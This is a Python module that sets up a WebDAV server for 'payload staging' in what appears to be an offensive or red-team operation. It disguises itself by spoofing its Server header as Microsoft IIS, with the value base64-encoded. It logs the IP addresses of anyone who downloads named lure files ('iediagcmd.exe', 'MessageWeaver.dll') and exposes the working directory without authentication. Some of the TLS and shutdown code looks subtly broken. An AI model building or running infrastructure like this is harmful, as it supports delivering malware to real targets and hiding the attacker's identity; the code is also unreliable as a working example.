# webdav_server.py
# Module for launching a lightweight WebDAV server for payload staging.

import os
import base64
import ssl
import time
from cheroot import wsgi
from wsgidav.wsgidav_app import WsgiDAVApp

class HeaderSpoofMiddleware:
    """Middleware to spoof the 'Server' HTTP header."""
    def __init__(self, app, server_tag_b64="TWljcm9zb2Z0LUlJUy8xMC4w"): # "Microsoft-IIS/10.0"
        self.app = app
        self.server_tag = base64.b64decode(server_tag_b64).decode('utf-8')

    def __call__(self, environ, start_response):
        def custom_start_response(status, headers, exc_info=None):
            new_headers = [h for h in headers if h[0].lower() != 'server']
            new_headers.append(('Server', self.server_tag))
            return start_response(status, new_headers, exc_info)
        return self.app(environ, custom_start_response)

class IntelMiddleware:
    """Middleware to log requests for critical assets, providing real-time feedback."""
    def __init__(self, app, watch_list=None):
        self.app = app
        self.watch = watch_list or ['/reports/iediagcmd.exe', '/reports/MessageWeaver.dll']

    def __call__(self, environ, start_response):
        path = environ.get('PATH_INFO', '')
        if path in self.watch:
            ts = time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime())
            remote_ip = environ.get('REMOTE_ADDR', '?.?.?.?')
            log_msg = f"[{ts} GMT] SIG_HIT: {remote_ip} -> {path}"
            print(log_msg)
        return self.app(environ, start_response)

class DAVServer:
    """A configurable WebDAV server with security and intelligence middleware."""
    def __init__(self, root_path: str, host: str, port: int, use_tls: bool = False, verbose: bool = True):
        self.root_path = root_path
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.verbose = verbose
        self.server = None

    def start(self):
        """Initializes and starts the Cheroot WSGI server."""
        try:
            if not os.path.exists(self.root_path):
                print(f"[*] Server root path '{self.root_path}' does not exist. Creating it.")
                os.makedirs(self.root_path)

            # Read-only provider for the root directory, serving the simulation scripts
            payloads_provider = {
                "root": os.getcwd(),  # Serve from the project's root directory
                "readonly": True,
            }

            config = {
                "provider_mapping": {
                    "/": self.root_path,
                    "/payloads": payloads_provider
                },
                "verbose": 1 if self.verbose else 0,
                "http_authenticator": {"domain_controller": None},
                "dir_browser": {"enable": True},
            }

            wsgidav_app = WsgiDAVApp(config)
            self.app = IntelMiddleware(HeaderSpoofMiddleware(wsgidav_app))
            self.server = wsgi.Server((self.host, self.port), self.app)

            if self.use_tls:
                ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
                ctx.load_cert_chain('cert.pem', 'key.pem')
                self.server.ssl_adapter = ctx
                print("[*] TLS/SSL is enabled.")

            protocol = "https" if self.use_tls and hasattr(self.server, 'ssl_adapter') and self.server.ssl_adapter else "http"
            print(f"[*] WebDAV server configured to serve files from: {os.path.abspath(self.root_path)}")
            print(f"[*] Starting WebDAV server on {protocol}://{self.host}:{self.port}...")
            self.server.start()
        except FileNotFoundError as e:
            print(f"[!] Critical Error: Could not find TLS certificate or key file: {e}. Please generate them or run without --tls.")
            # Explicitly set ssl_adapter to None on failure
            if self.server:
                self.server.ssl_adapter = None
        except OSError as e:
            if "Address already in use" in str(e):
                print(f"[!] Critical Error: Port {self.port} is already in use.")
            elif "Permission denied" in str(e) and self.port < 1024:
                print(f"[!] Critical Error: Permission denied to bind to port {self.port}. Try a port > 1023 or run with sudo.")
            else:
                print(f"[!] Critical OS Error on startup: {e}")
        except KeyboardInterrupt:
            print("\n[*] User interrupted. Stopping server.")
            if self.server:
                self.server.stop()
        except Exception as e:
            print(f"[!] An unexpected error occurred on startup: {e}")

    def stop(self):
        """Stops the Cheroot WSGI server if it is running."""
        if self.server and self.server.thread:
            print("[*] Stopping WebDAV server.")
            self.server.stop()
            self.server = None
